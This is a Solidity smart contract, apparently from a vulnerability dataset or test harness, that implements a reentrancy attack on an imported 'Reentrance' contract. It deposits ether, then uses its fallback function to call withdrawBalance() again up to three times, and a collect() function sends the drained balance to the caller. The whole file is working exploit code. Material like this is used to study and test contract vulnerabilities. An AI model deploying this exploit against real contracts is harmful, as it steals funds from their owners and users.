pragma solidity ^0.4.24;
import "../dataset/reentrancy/reentrancy_simple.sol";

contract ReentrancyAttacker {
    Reentrance public victim;
    uint public count;

    constructor(address _victim) public {
        victim = Reentrance(_victim);
    }

    function attack() public payable {
        victim.addToBalance.value(msg.value)();
        victim.withdrawBalance();
    }

    function () public payable {
        if (address(victim).balance >= msg.value && count < 3) {
            count++;
            victim.withdrawBalance();
        }
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }
}
